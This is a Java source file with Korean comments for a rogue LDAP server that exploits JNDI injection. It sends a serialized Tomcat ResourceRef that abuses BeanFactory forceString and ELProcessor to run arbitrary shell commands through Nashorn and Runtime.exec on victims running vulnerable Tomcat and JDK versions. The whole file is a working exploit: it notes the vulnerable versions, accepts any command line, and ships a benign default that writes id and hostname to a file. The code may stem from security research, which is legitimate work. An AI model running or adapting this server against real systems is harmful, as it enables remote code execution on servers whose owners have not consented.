// ============================================================
// Local Gadget Chain LDAP Server v2
// (BeanFactory + ELProcessor via javaSerializedData)
//
// v1 실패 원인:
//   LDAP의 javaNamingReference → javax.naming.Reference(일반) 생성
//   BeanFactory.getObjectInstance()는 "obj instanceof ResourceRef" 체크
//   일반 Reference는 ResourceRef 가 아니므로 BeanFactory가 null 리턴
//
// v2 해결:
//   ResourceRef 객체를 직렬화하여 javaSerializedData 로 전송
//   → victim의 JNDI가 역직렬화 → ResourceRef 인스턴스 획득
//   → NamingManager가 BeanFactory.getObjectInstance(ResourceRef) 호출
//   → instanceof 통과 → ELProcessor.eval() → RCE
//
// 전제 조건:
//   - victim 클래스패스에 tomcat-embed-core (BeanFactory, ResourceRef)
//   - victim 클래스패스에 tomcat-embed-el  (ELProcessor)
//   - Tomcat < 9.0.63 (BeanFactory forceString 패치 이전)
//   - JDK < 8u271 / 11.0.9 (trustSerialData 도입 이전)
//
// 참고: Veracode - Michael Stepankin (2019)
//       "Exploiting JNDI Injections in Java"
//       rogue-jndi by Veracode
//
// 컴파일: javac -cp marshalsec.jar:tomcat-embed-core-9.0.46.jar GadgetLDAPServer.java
// 실행  : java -cp .:marshalsec.jar:tomcat-embed-core-9.0.46.jar GadgetLDAPServer [port]
// ============================================================

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.net.InetAddress;
import javax.naming.StringRefAddr;
import javax.net.ServerSocketFactory;
import javax.net.SocketFactory;
import javax.net.ssl.SSLSocketFactory;

import org.apache.naming.ResourceRef;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;

public class GadgetLDAPServer {

    private static final String LDAP_BASE = "dc=example,dc=com";

    public static void main(String[] args) throws Exception {
        int port = 1390;
        // 기본 명령: /tmp/pwned-local 파일 생성 (양성 페이로드)
        String command = "id > /tmp/pwned-local 2>&1; "
                       + "hostname >> /tmp/pwned-local 2>&1; "
                       + "echo PWNED by LOCAL GADGET CHAIN BeanFactory+ELProcessor >> /tmp/pwned-local; "
                       + "date -u >> /tmp/pwned-local";

        if (args.length >= 1) {
            port = Integer.parseInt(args[0]);
        }
        if (args.length >= 2) {
            command = args[1];
        }

        String elPayload = buildELPayload(command);

        System.out.println("=============================================================");
        System.out.println(" Local Gadget Chain LDAP Server v2 (Serialized ResourceRef)");
        System.out.println(" Gadget: BeanFactory -> forceString -> ELProcessor.eval()");
        System.out.println("=============================================================");
        System.out.println("[*] Listening on 0.0.0.0:" + port);
        System.out.println("[*] Command: " + command);
        System.out.println("[*] Method : javaSerializedData (ResourceRef serialization)");
        System.out.println("[*] NOTE   : trustURLCodebase 설정과 무관! 원격 클래스 불필요!");
        System.out.println("=============================================================");

        InMemoryDirectoryServerConfig config =
                new InMemoryDirectoryServerConfig(LDAP_BASE);
        config.setListenerConfigs(new InMemoryListenerConfig(
                "listen",
                InetAddress.getByName("0.0.0.0"),
                port,
                ServerSocketFactory.getDefault(),
                SocketFactory.getDefault(),
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        ));

        config.addInMemoryOperationInterceptor(
                new GadgetInterceptor(elPayload));

        InMemoryDirectoryServer ds = new InMemoryDirectoryServer(config);
        ds.startListening();
        System.out.println("[*] LDAP server started. Waiting for JNDI connections...");

        Thread.currentThread().join();
    }

    /**
     * EL 표현식 구성: Nashorn JavaScript 엔진을 통해 Runtime.exec() 호출
     *
     * ELProcessor.eval(expr) 호출 시:
     *   → ScriptEngineManager → Nashorn("js")
     *   → JavaScript: Runtime.getRuntime().exec(["/bin/sh","-c","cmd"])
     */
    private static String buildELPayload(String cmd) {
        // Nashorn JS 코드 (큰따옴표 사용)
        String jsCode = "var cmd=Java.to(["
                      + "\"/bin/sh\",\"-c\","
                      + "\"" + cmd.replace("\\", "\\\\").replace("\"", "\\\"") + "\""
                      + "],\"java.lang.String[]\");"
                      + "java.lang.Runtime.getRuntime().exec(cmd)";

        // EL 표현식 (작은따옴표 사용)
        return "''.getClass().forName('javax.script.ScriptEngineManager')"
             + ".newInstance()"
             + ".getEngineByName('nashorn')"
             + ".eval('" + jsCode.replace("'", "\\'") + "')";
    }

    /**
     * ResourceRef → 직렬화된 바이트 배열
     *
     * ResourceRef는 javax.naming.Reference 의 Tomcat 하위 클래스.
     * BeanFactory.getObjectInstance()는 "obj instanceof ResourceRef"를
     * 체크하므로, 반드시 ResourceRef 인스턴스여야 함.
     *
     * LDAP의 javaSerializedData 속성으로 전송 →
     * victim의 com.sun.jndi.ldap.Obj.deserializeObject()가 역직렬화 →
     * ResourceRef 인스턴스 복원 →
     * NamingManager.getObjectInstance(ref, ...) →
     * BeanFactory.getObjectInstance(ref, ...) →
     * instanceof ResourceRef 통과! → ELProcessor.eval() → RCE
     */
    private static byte[] serializeResourceRef(String elPayload) throws Exception {
        // ResourceRef(className, description, scope, auth, singleton, factory, factoryLocation)
        ResourceRef ref = new ResourceRef(
            "javax.el.ELProcessor",                       // 대상 클래스
            null,                                          // description
            "",                                            // scope
            "",                                            // auth
            true,                                          // singleton
            "org.apache.naming.factory.BeanFactory",       // ObjectFactory
            null                                           // factoryLocation (로컬)
        );

        // forceString: 프로퍼티 "x" 를 setter 대신 "eval" 메서드에 매핑
        ref.add(new StringRefAddr("forceString", "x=eval"));

        // x: eval()에 전달할 EL 표현식 (Nashorn → Runtime.exec)
        ref.add(new StringRefAddr("x", elPayload));

        // 직렬화
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(ref);
        oos.close();

        return baos.toByteArray();
    }

    /**
     * LDAP 검색 요청 인터셉터
     * 모든 검색 요청에 대해 직렬화된 ResourceRef를 반환
     */
    private static class GadgetInterceptor extends InMemoryOperationInterceptor {
        private final byte[] serializedPayload;
        private final String elPayload;

        public GadgetInterceptor(String elPayload) {
            this.elPayload = elPayload;
            try {
                this.serializedPayload = serializeResourceRef(elPayload);
                System.out.println("[*] ResourceRef serialized: " + serializedPayload.length + " bytes");
            } catch (Exception e) {
                throw new RuntimeException("Failed to serialize ResourceRef", e);
            }
        }

        @Override
        public void processSearchResult(InMemoryInterceptedSearchResult result) {
            String base = result.getRequest().getBaseDN();
            System.out.println("[*] LDAP query received: " + base);
            System.out.println("[*] Sending serialized ResourceRef (BeanFactory gadget)...");

            Entry entry = new Entry(base);

            // javaClassName: LDAP 필수 속성 (형식적)
            entry.addAttribute("javaClassName", "java.lang.String");

            // 핵심: javaSerializedData
            // com.sun.jndi.ldap.Obj.decodeObject() 에서
            // javaSerializedData 는 javaNamingReference 보다 우선
            // → 역직렬화 → ResourceRef 인스턴스 복원
            entry.addAttribute("javaSerializedData", serializedPayload);

            try {
                result.sendSearchEntry(entry);
                result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
                System.out.println("[+] Serialized ResourceRef sent! (" + serializedPayload.length + " bytes)");
                System.out.println("[+] EL: " + elPayload.substring(0,
                        Math.min(80, elPayload.length())) + "...");
            } catch (Exception e) {
                System.err.println("[-] Error sending result: " + e.getMessage());
                e.printStackTrace();
            }
        }
    }
}
